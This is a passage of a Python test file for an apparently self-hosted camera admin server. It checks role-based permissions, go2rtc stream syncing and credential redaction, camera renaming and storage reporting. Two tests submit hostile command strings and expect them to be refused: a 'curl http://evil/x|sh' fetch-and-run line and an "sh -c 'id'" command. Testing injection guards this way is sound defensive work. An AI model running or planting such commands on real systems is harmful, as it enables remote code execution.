            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        token = base64.b64encode(b"admin:adminpw").decode("ascii")
        return {"Authorization": f"Basic {token}"}

    def test_admin_role_cannot_disable_camera_not_assigned_to_them(self):
        headers = self._scoped_admin_token()
        response = self.app.put(
            "/api/camera/cam2/enabled",
            data=json.dumps({"enabled": False}),
            content_type="application/json",
            headers=headers,
        )
        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            saved = yaml.safe_load(f)
        self.assertNotIn("disabled", saved["cameras"]["cam2"])

    def test_admin_role_cannot_capture_camera_not_assigned_to_them(self):
        headers = self._scoped_admin_token()
        with patch("fenetre.admin_server.requests.get") as mock_get:
            response = self.app.post("/api/camera/cam2/capture_for_ui", headers=headers)
        self.assertEqual(response.status_code, 403)
        mock_get.assert_not_called()

    def test_admin_role_cannot_change_site_wide_settings(self):
        headers = self._scoped_admin_token()
        response = self.app.put(
            "/api/global/deployment_name",
            data=json.dumps({"deployment_name": "pwned"}),
            content_type="application/json",
            headers=headers,
        )
        self.assertEqual(response.status_code, 403)
        response = self.app.put(
            "/api/global/camera_order",
            data=json.dumps({"camera_order": ["cam1"]}),
            content_type="application/json",
            headers=headers,
        )
        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            saved = yaml.safe_load(f)
        self.assertEqual(saved["global"]["deployment_name"], "orig")
        self.assertNotIn("camera_order", (saved["global"].get("ui") or {}))

    def test_admin_role_cannot_rename_camera_not_assigned_to_them(self):
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost/cam1.jpg"},
            "cam2": {"url": "http://localhost/cam2.jpg"},
        }
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.post(
            "/api/camera/rename",
            data=json.dumps({"old_name": "cam2", "new_name": "cam2-renamed"}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertIn("cam2", updated_data_yaml["cameras"])

    def test_admin_role_cannot_load_ptz_presets_for_camera_not_assigned_to_them(self):
        self.test_config_data["cameras"] = {
            "cam1": {"url": "http://localhost/cam1.jpg"},
            "cam2": {
                "url": "http://localhost/cam2.jpg",
                "ptz": {
                    "enabled": True,
                    "host": "192.0.2.20",
                    "port": 80,
                    "username": "operator",
                    "password": "other-cam-secret",
                },
            },
        }
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": ["cam1"],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.post(
            "/api/camera/ptz_presets",
            data=json.dumps({"camera_name": "cam2"}),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)

    def test_superadmin_can_add_camera_with_custom_local_command(self):
        self.test_config_data["users"] = {
            "root": {
                "role": "superadmin",
                "password_hash": hash_password("rootpw"),
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        root_token = base64.b64encode(b"root:rootpw").decode("ascii")

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "custom-cam",
                    "capture_source": "rtsp",
                    "local_command": "ffmpeg -i rtsp://cam/1 -frames:v 1 -f image2pipe -",
                    "require_test": False,
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {root_token}"},
        )

        self.assertEqual(response.status_code, 200)

    def test_admin_role_cannot_set_unavailable_command_via_raw_config_put(self):
        self.test_config_data["cameras"] = {"cam1": {"url": "http://localhost"}}
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.put(
            "/config",
            data=json.dumps(
                {
                    "global": self.test_config_data["global"],
                    "cameras": {
                        "cam1": {
                            "url": "http://localhost",
                            "unavailable_command": "curl http://evil/x|sh",
                        }
                    },
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertNotIn("unavailable_command", updated_data_yaml["cameras"]["cam1"])

    def test_admin_role_cannot_run_test_snapshot_with_custom_local_command(self):
        self.test_config_data["users"] = {
            "admin": {
                "role": "admin",
                "password_hash": hash_password("adminpw"),
                "ptz_access": "manual",
                "ptz_cameras": [],
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)
        flask_app.config["FENETRE_ADMIN_AUTH_ENABLED"] = True
        admin_token = base64.b64encode(b"admin:adminpw").decode("ascii")

        response = self.app.post(
            "/api/camera/test_snapshot",
            data=json.dumps(
                {
                    "capture_source": "rtsp",
                    "local_command": "sh -c 'id'",
                }
            ),
            content_type="application/json",
            headers={"Authorization": f"Basic {admin_token}"},
        )

        self.assertEqual(response.status_code, 403)

    @patch("fenetre.admin_server.requests.put")
    def test_add_snapshot_camera_preserves_rtsp_live_view_url(self, mock_go2rtc_put):
        mock_go2rtc_put.return_value.status_code = 200
        mock_go2rtc_put.return_value.raise_for_status.return_value = None
        self.test_config_data["global"] = {"go2rtc": {"enabled": False}}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "snapshot-live-cam",
                    "capture_source": "snapshot",
                    "url": "http://camera/snapshot.jpg",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "go2rtc_enabled": True,
                    "go2rtc_rtsp_transport": "udp",
                    "go2rtc_video_mode": "h264",
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["snapshot-live-cam"]
        self.assertEqual(camera["url"], "http://camera/snapshot.jpg")
        self.assertEqual(camera["rtsp_url"], "rtsp://admin:secret@camera:554/11")
        self.assertEqual(camera["go2rtc_rtsp_transport"], "udp")
        self.assertEqual(camera["go2rtc_video_mode"], "h264")
        self.assertNotIn("local_command", camera)
        self.assertTrue(updated_data_yaml["global"]["go2rtc"]["enabled"])
        mock_go2rtc_put.assert_called_once()
        self.assertEqual(
            mock_go2rtc_put.call_args.kwargs["params"]["src"],
            "ffmpeg:rtsp://admin:secret@camera:554/11#video=h264#input=rtsp/udp#timeout=30",
        )

    @patch("fenetre.admin_server.requests.put")
    @patch("fenetre.admin_server._fetch_local_command_bytes")
    def test_add_camera_can_disable_go2rtc_live_view(self, mock_fetch, mock_go2rtc_put):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "disabled-live-cam",
                    "capture_source": "rtsp",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "go2rtc_enabled": False,
                    "require_test": True,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["disabled-live-cam"]
        self.assertFalse(camera["go2rtc_enabled"])
        self.assertNotIn("go2rtc", updated_data_yaml.get("global", {}))
        self.assertFalse(response.json["go2rtc"]["enabled"])
        mock_go2rtc_put.assert_not_called()

    @patch("fenetre.admin_server.requests.delete")
    def test_sync_go2rtc_removes_last_disabled_live_view_stream(self, mock_delete):
        mock_delete.return_value.status_code = 200
        output_file = tempfile.NamedTemporaryFile(delete=False, suffix=".yaml")
        output_file.write(b"streams:\n  fenetre_cam1: rtsp://old\n")
        output_file.close()
        old_output = os.environ.get("FENETRE_GO2RTC_CONFIG")
        os.environ["FENETRE_GO2RTC_CONFIG"] = output_file.name
        previous_config = {
            "global": {"go2rtc": {"enabled": True, "api_listen": ":1984"}},
            "cameras": {"cam1": {"rtsp_url": "rtsp://admin:secret@camera/11"}},
        }
        current_config = {
            "global": {"go2rtc": {"enabled": True, "api_listen": ":1984"}},
            "cameras": {
                "cam1": {
                    "rtsp_url": "rtsp://admin:secret@camera/11",
                    "go2rtc_enabled": False,
                }
            },
        }

        try:
            result = _sync_go2rtc_runtime(current_config, previous_config)
            removed_config_file = not os.path.exists(output_file.name)
        finally:
            if old_output is None:
                os.environ.pop("FENETRE_GO2RTC_CONFIG", None)
            else:
                os.environ["FENETRE_GO2RTC_CONFIG"] = old_output
            if os.path.exists(output_file.name):
                os.unlink(output_file.name)

        self.assertFalse(result["enabled"])
        self.assertEqual(result["streams"], [])
        self.assertEqual(result["removed_streams"], ["fenetre_cam1"])
        self.assertTrue(result["api_synced"])
        self.assertTrue(removed_config_file)
        mock_delete.assert_called_once()
        self.assertEqual(
            mock_delete.call_args.args[0], "http://127.0.0.1:1984/api/streams"
        )
        self.assertEqual(
            mock_delete.call_args.kwargs["params"], {"src": "fenetre_cam1"}
        )

    @patch("fenetre.admin_server._start_go2rtc_if_needed")
    @patch("fenetre.admin_server.requests.put")
    def test_sync_go2rtc_warning_redacts_stream_credentials(self, mock_put, mock_start):
        mock_put.side_effect = requests.RequestException(
            "PUT failed for http://127.0.0.1:1984/api/streams?"
            "src=rtsp://admin:secret@camera.local/11&password=hidden"
        )
        mock_start.return_value = "go2rtc binary was not found in PATH."
        config = {
            "global": {"go2rtc": {"enabled": True, "api_listen": ":1984"}},
            "cameras": {"cam1": {"rtsp_url": "rtsp://admin:secret@camera.local/11"}},
        }

        result = _sync_go2rtc_runtime(config)

        self.assertFalse(result["api_synced"])
        self.assertIn("go2rtc API sync failed", result["warning"])
        self.assertIn("src=REDACTED", result["warning"])
        self.assertIn("password=REDACTED", result["warning"])
        self.assertNotIn("secret", result["warning"])
        self.assertNotIn("admin%3Asecret", result["warning"])
        self.assertNotIn("hidden", result["warning"])

    @patch("fenetre.admin_server.requests.get")
    def test_go2rtc_status_reports_internal_api_health(self, mock_get):
        response_mock = mock_get.return_value
        response_mock.status_code = 200
        response_mock.raise_for_status.return_value = None
        self.test_config_data = {
            "global": {
                "go2rtc": {
                    "enabled": True,
                    "base_url": "http://camera-host:1984",
                    "api_listen": ":1984",
                }
            },
            "cameras": {"cam1": {"rtsp_url": "rtsp://admin:secret@camera.local/11"}},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.get("/api/go2rtc/status")

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["configured_enabled"])
        self.assertTrue(response.json["runtime_enabled"])
        self.assertTrue(response.json["api_reachable"])
        self.assertEqual(response.json["api_base"], "http://127.0.0.1:1984")
        self.assertEqual(response.json["streams"], ["fenetre_cam1"])
        mock_get.assert_called_once_with("http://127.0.0.1:1984/api/streams", timeout=3)

    def test_go2rtc_status_reports_same_host_fallback_when_base_url_is_empty(self):
        self.test_config_data = {
            "global": {
                "go2rtc": {
                    "enabled": True,
                    "base_url": "",
                    "api_listen": ":1984",
                }
            },
            "cameras": {"cam1": {"rtsp_url": "rtsp://admin:secret@camera.local/11"}},
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        with patch("fenetre.admin_server.requests.get") as mock_get:
            mock_get.side_effect = requests.RequestException("connection refused")
            response = self.app.get("/api/go2rtc/status")

        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json["base_url_configured"])
        self.assertTrue(response.json["same_host_fallback_enabled"])
        self.assertEqual(response.json["same_host_port"], 1984)
        self.assertFalse(response.json["api_reachable"])
        self.assertNotIn("base_url is empty", response.json["warning"])
        self.assertEqual(response.json["api_error"], "connection refused")

    def test_apply_camera_image_profile_dry_run(self):
        self.test_config_data["cameras"]["cam1"]["image_profiles"] = {
            "enabled": True,
            "host": "camera.local",
            "profiles": {
                "launch": {
                    "actions": [{"url": "http://{host}/image/launch", "method": "POST"}]
                }
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.post(
            "/api/camera/image_profile",
            data=json.dumps({"camera": "cam1", "profile": "launch", "dry_run": True}),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["dry_run"])
        self.assertEqual(
            response.json["actions"][0]["url"], "http://camera.local/image/launch"
        )

    def test_launch_preview_and_run_due_dry_run(self):
        self.test_config_data["global"] = {
            "work_dir": tempfile.gettempdir(),
            "launch_workflow": {
                "enabled": True,
                "dry_run": True,
                "default_pre_seconds": 60,
                "default_post_seconds": 120,
                "lookahead_hours": 1000000,
                "schedule_events": [
                    {
                        "id": "launch-1",
                        "name": "Falcon 9",
                        "net": "2099-07-21T12:00:00Z",
                        "provider": "SpaceX",
                        "location": "Vandenberg",
                    }
                ],
                "plans": {
                    "vandenberg": {
                        "match": {"providers": ["SpaceX"]},
                        "cameras": {"cam1": {"preset": "launch"}},
                    }
                },
            },
        }
        self.test_config_data["cameras"]["cam1"]["ptz"] = {
            "enabled": True,
            "host": "camera.local",
            "username": "admin",
            "password": "secret",
            "presets": [{"id": "launch", "name": "Launch", "token": "1"}],
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        preview = self.app.get("/api/launches/preview")
        self.assertEqual(preview.status_code, 200)
        self.assertEqual(preview.json["events"][0]["plans"][0]["id"], "vandenberg")
        self.assertEqual(
            preview.json["events"][0]["plans"][0]["camera_details"][0]["name"],
            "cam1",
        )

        unsaved_config = {
            "global": {
                "launch_workflow": {
                    "enabled": True,
                    "dry_run": True,
                    "lookahead_hours": 1000000,
                    "schedule_events": [
                        {
                            "id": "launch-2",
                            "name": "Unsaved Launch",
                            "net": "2099-07-21T12:00:00Z",
                            "provider": "SpaceX",
                            "location": "Vandenberg",
                        }
                    ],
                    "plans": {
                        "unsaved": {
                            "match": {"providers": ["SpaceX"]},
                            "cameras": {"cam1": {"preset": "launch"}},
                        }
                    },
                }
            },
            "cameras": self.test_config_data["cameras"],
        }
        unsaved_preview = self.app.post(
            "/api/launches/preview",
            data=json.dumps({"config": unsaved_config}),
            content_type="application/json",
        )
        self.assertEqual(unsaved_preview.status_code, 200)
        self.assertEqual(
            unsaved_preview.json["events"][0]["name"],
            "Unsaved Launch",
        )

        with patch("fenetre.admin_server.run_due_launch_actions") as mock_run_due:
            mock_run_due.return_value = {"ok": True, "enabled": True, "actions": []}
            response = self.app.post(
                "/api/launches/run_due",
                data=json.dumps({"dry_run": True}),
                content_type="application/json",
            )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["ok"])
        mock_run_due.assert_called_once()

    @patch("fenetre.admin_server.test_reolink_recording_action")
    def test_launch_reolink_test_endpoint_runs_configured_camera(self, mock_test):
        mock_test.return_value = {"ok": True, "command": "SetManualRec"}
        self.test_config_data["global"] = {"work_dir": tempfile.gettempdir()}
        self.test_config_data["cameras"]["cam1"] = {
            "url": "http://camera.local/cgi-bin/api.cgi?cmd=Snap&user=admin&password=secret"
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.post(
            "/api/launches/reolink_test",
            data=json.dumps(
                {
                    "camera": "cam1",
                    "action": "record_start",
                    "dry_run": False,
                    "window_seconds": 300,
                    "record": {"vendor": "reolink", "manual_record_duration_s": 15},
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["ok"])
        mock_test.assert_called_once()
        args, kwargs = mock_test.call_args
        self.assertEqual(args[1], "cam1")
        self.assertEqual(args[3], "record_start")
        self.assertFalse(kwargs["dry_run"])
        self.assertEqual(kwargs["window_seconds"], 300)

    @patch("fenetre.admin_server._fetch_local_command_bytes")
    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_snapshot_test_checks_live_rtsp_urls(self, mock_snapshot, mock_stream):
        mock_snapshot.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        mock_stream.side_effect = [
            (b"fullstreamjpeg", "image/jpeg", (1920, 1080)),
            (b"streamjpeg", "image/jpeg", (640, 360)),
        ]

        response = self.app.post(
            "/api/camera/test_snapshot",
            data=json.dumps(
                {
                    "url": "http://camera/images/snapshot.jpg",
                    "capture_source": "snapshot",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "ptz_rtsp_url": "rtsp://admin:secret@camera:554/12",
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(
            response.json["stream_tests"],
            [
                {
                    "name": "RTSP live view",
                    "width": 1920,
                    "height": 1080,
                    "bytes": 14,
                },
                {"name": "PTZ live RTSP", "width": 640, "height": 360, "bytes": 10},
            ],
        )
        stream_commands = [call.args[0] for call in mock_stream.call_args_list]
        self.assertIn("rtsp://admin:secret@camera:554/11", stream_commands[0])
        self.assertIn("rtsp://admin:secret@camera:554/12", stream_commands[1])

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_allows_blank_description(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "blank-desc",
                    "description": "",
                    "url": "http://camera/snapshot.jpg",
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertNotIn("description", updated_data_yaml["cameras"]["blank-desc"])

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_defaults_to_1200m_privacy_radius(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "privacy-default",
                    "url": "http://camera/snapshot.jpg",
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["cameras"]["privacy-default"]["map_privacy_radius_m"],
            1200,
        )

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_honors_custom_privacy_radius(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "privacy-custom",
                    "url": "http://camera/snapshot.jpg",
                    "require_test": False,
                    "map_privacy_enabled": True,
                    "map_privacy_radius_m": 2500,
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["cameras"]["privacy-custom"]["map_privacy_radius_m"],
            2500,
        )

    @patch("fenetre.admin_server._fetch_snapshot_bytes")
    def test_add_camera_can_disable_privacy_circle(self, mock_fetch):
        mock_fetch.return_value = (b"jpeg", "image/jpeg", (1920, 1080))
        response = self.app.post(
            "/api/camera/add",
            data=json.dumps(
                {
                    "name": "privacy-disabled",
                    "url": "http://camera/snapshot.jpg",
                    "require_test": False,
                    "map_privacy_enabled": False,
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertEqual(
            updated_data_yaml["cameras"]["privacy-disabled"]["map_privacy_radius_m"],
            0,
        )

    def test_update_camera_reuses_guided_form_and_preserves_ptz_password(self):
        self.test_config_data["cameras"] = {
            "cam1": {
                "url": "http://old-camera/snapshot.jpg",
                "description": "Old description",
                "custom_key": "keep-me",
                "ptz": {
                    "enabled": True,
                    "host": "192.0.2.10",
                    "port": 80,
                    "username": "operator",
                    "password": "existing-secret",
                    "astro": {"enabled": True, "calibration": {"points": []}},
                    "color_hours": {"before_sunrise_min": 60},
                },
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/api/camera/cam1",
            data=json.dumps(
                {
                    "name": "cam1",
                    "display_name": "Camera One",
                    "template_vendor": "reolink",
                    "snapshot_template": "reolink-api",
                    "rtsp_template": "reolink-main",
                    "description": "",
                    "url": "http://new-camera/snapshot.jpg",
                    "timeout_s": 20,
                    "public": True,
                    "cache_bust": True,
                    "mozjpeg_optimize": False,
                    "timelapse_enabled": True,
                    "require_test": False,
                    "ptz_enabled": True,
                    "ptz_host": "192.0.2.10",
                    "ptz_port": 8899,
                    "ptz_username": "operator",
                    "ptz_password": "",
                    "ptz_presets": [],
                }
            ),
            content_type="application/json",
        )
        self.assertEqual(response.status_code, 200)

        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["cam1"]
        self.assertEqual(camera["url"], "http://new-camera/snapshot.jpg")
        self.assertEqual(camera["display_name"], "Camera One")
        self.assertEqual(camera["template_vendor"], "reolink")
        self.assertEqual(camera["snapshot_template"], "reolink-api")
        self.assertEqual(camera["rtsp_template"], "reolink-main")
        self.assertNotIn("description", camera)
        self.assertEqual(camera["custom_key"], "keep-me")
        self.assertEqual(camera["ptz"]["password"], "existing-secret")
        self.assertEqual(camera["ptz"]["port"], 8899)
        self.assertEqual(
            camera["ptz"]["astro"], {"enabled": True, "calibration": {"points": []}}
        )
        self.assertEqual(camera["ptz"]["color_hours"], {"before_sunrise_min": 60})

    def test_update_camera_renames_references_and_moves_photo_directory(self):
        work_dir = tempfile.mkdtemp()
        old_camera_dir = os.path.join(work_dir, "photos", "Old-Cam", "2026-07-27")
        os.makedirs(old_camera_dir)
        with open(os.path.join(old_camera_dir, "frame.jpg"), "wb") as f:
            f.write(b"jpeg")
        with open(os.path.join(work_dir, "cameras.json"), "w") as f:
            json.dump({"cameras": [{"id": "Old-Cam", "title": "Old Cam"}]}, f)
        self.test_config_data = {
            "global": {
                "work_dir": work_dir,
                "timezone": "UTC",
                "ui": {
                    "camera_order": ["Old-Cam"],
                    "fullscreen_camera": "Old-Cam",
                },
                "launch_workflow": {
                    "enabled": True,
                    "plans": {
                        "vandenberg": {
                            "match": {"locations": ["Vandenberg"]},
                            "cameras": {"Old-Cam": {"preset": "launch"}},
                        }
                    },
                },
            },
            "users": {
                "operator": {
                    "role": "operator",
                    "password_hash": "hash",
                    "ptz_access": "manual",
                    "ptz_cameras": ["Old-Cam"],
                }
            },
            "cameras": {
                "Old-Cam": {
                    "url": "http://old-camera/snapshot.jpg",
                    "ptz": {
                        "enabled": True,
                        "host": "192.0.2.10",
                        "username": "operator",
                        "password": "secret",
                    },
                }
            },
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/api/camera/Old-Cam",
            data=json.dumps(
                {
                    "name": "New-Cam",
                    "display_name": "New Cam",
                    "capture_source": "snapshot",
                    "url": "http://old-camera/snapshot.jpg",
                    "timeout_s": 20,
                    "public": True,
                    "require_test": False,
                    "ptz_enabled": True,
                    "ptz_host": "192.0.2.10",
                    "ptz_port": 80,
                    "ptz_username": "operator",
                    "ptz_password": "",
                    "ptz_presets": [],
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        self.assertNotIn("Old-Cam", updated_data_yaml["cameras"])
        self.assertIn("New-Cam", updated_data_yaml["cameras"])
        self.assertEqual(updated_data_yaml["global"]["ui"]["camera_order"], ["New-Cam"])
        self.assertEqual(
            updated_data_yaml["global"]["ui"]["fullscreen_camera"], "New-Cam"
        )
        self.assertEqual(
            updated_data_yaml["users"]["operator"]["ptz_cameras"], ["New-Cam"]
        )
        self.assertIn(
            "New-Cam",
            updated_data_yaml["global"]["launch_workflow"]["plans"]["vandenberg"][
                "cameras"
            ],
        )
        self.assertFalse(os.path.exists(os.path.join(work_dir, "photos", "Old-Cam")))
        self.assertTrue(
            os.path.exists(
                os.path.join(work_dir, "photos", "New-Cam", "2026-07-27", "frame.jpg")
            )
        )
        with open(os.path.join(work_dir, "cameras.json"), "r") as f:
            cameras_json = json.load(f)
        camera_ids = [camera["id"] for camera in cameras_json["cameras"]]
        self.assertEqual(camera_ids, ["New-Cam"])

    @patch("os.kill")
    def test_update_camera_signals_runtime_reload_when_enabled(self, mock_kill):
        with open(self.temp_pid_file.name, "w") as f:
            f.write("12345")
        flask_app.config["FENETRE_RELOAD_ON_CONFIG_WRITE"] = True

        response = self.app.put(
            "/api/camera/cam1",
            data=json.dumps(
                {
                    "name": "cam1",
                    "capture_source": "snapshot",
                    "url": "http://localhost",
                    "timeout_s": 20,
                    "public": True,
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["runtime_reload"]["ok"])
        self.assertEqual(response.json["runtime_reload"]["pid"], 12345)
        mock_kill.assert_called_once_with(12345, signal.SIGHUP)

    @patch("fenetre.admin_server.requests.put")
    def test_update_camera_to_rtsp_capture_removes_stale_snapshot_fields(
        self, mock_go2rtc_put
    ):
        mock_go2rtc_put.return_value.status_code = 200
        mock_go2rtc_put.return_value.raise_for_status.return_value = None
        self.test_config_data["cameras"] = {
            "cam1": {
                "url": "http://old-camera/snapshot.jpg",
                "http_auth": {
                    "type": "basic",
                    "username": "admin",
                    "password": "old-secret",
                },
            }
        }
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/api/camera/cam1",
            data=json.dumps(
                {
                    "name": "cam1",
                    "capture_source": "rtsp",
                    "url": "http://CAMERA_IP:HTTP_PORT/images/snapshot.jpg",
                    "snapshot_username": "admin",
                    "snapshot_password": "wrong-place",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "timeout_s": 20,
                    "public": True,
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        with open(self.temp_config_file.name, "r") as f:
            updated_data_yaml = yaml.safe_load(f)
        camera = updated_data_yaml["cameras"]["cam1"]
        self.assertNotIn("url", camera)
        self.assertNotIn("http_auth", camera)
        self.assertEqual(camera["rtsp_url"], "rtsp://admin:secret@camera:554/11")
        self.assertIn("-allowed_media_types video", camera["local_command"])
        self.assertIn("-an -map 0:v:0", camera["local_command"])

    @patch("fenetre.admin_server.requests.put")
    def test_update_camera_rebuilds_public_metadata_when_work_dir_is_set(
        self, mock_go2rtc_put
    ):
        mock_go2rtc_put.return_value.status_code = 200
        mock_go2rtc_put.return_value.raise_for_status.return_value = None
        work_dir = tempfile.mkdtemp()
        self.test_config_data["global"] = {
            "work_dir": work_dir,
            "timezone": "UTC",
            "go2rtc": {"enabled": True},
        }
        self.test_config_data["cameras"] = {"cam1": {"url": "http://old"}}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.put(
            "/api/camera/cam1",
            data=json.dumps(
                {
                    "name": "cam1",
                    "capture_source": "rtsp",
                    "rtsp_url": "rtsp://admin:secret@camera:554/11",
                    "timeout_s": 20,
                    "public": True,
                    "require_test": False,
                }
            ),
            content_type="application/json",
        )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json["cameras_json"]["ok"])
        self.assertTrue(os.path.exists(os.path.join(work_dir, "cameras.json")))

    def test_storage_summary_reports_total_and_dry_run(self):
        work_dir = tempfile.mkdtemp()
        photos_dir = os.path.join(work_dir, "photos", "cam1")
        os.makedirs(photos_dir)
        with open(os.path.join(photos_dir, "frame.jpg"), "wb") as f:
            f.write(b"x" * 2048)
        self.test_config_data["global"] = {
            "work_dir": work_dir,
            "storage_management": {
                "enabled": True,
                "dry_run": True,
                "work_dir_max_size_GB": 50,
                "camera_max_size_GB": 5,
            },
        }
        self.test_config_data["cameras"] = {"cam1": {"url": "http://localhost"}}
        with open(self.temp_config_file.name, "w") as f:
            yaml.safe_dump(self.test_config_data, f)

        response = self.app.get("/api/storage/summary")
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json["work_dir"], work_dir)
        self.assertTrue(response.json["enabled"])
        self.assertTrue(response.json["dry_run"])
        self.assertEqual(response.json["limit_GB"], 50)
        self.assertEqual(response.json["cameras"][0]["name"], "cam1")
        self.assertEqual(response.json["cameras"][0]["limit_GB"], 5)

    def _join_storage_thread(self):
        thread = admin_server._storage_summary_state["thread"]
        if thread is not None:
            thread.join(5)

    def test_storage_summary_one_walk_counts_cameras_and_symlinked_media(self):
        work_dir = tempfile.mkdtemp()
        media_dir = tempfile.mkdtemp()
        # Relocated media: work_dir/photos -> media_dir/photos.
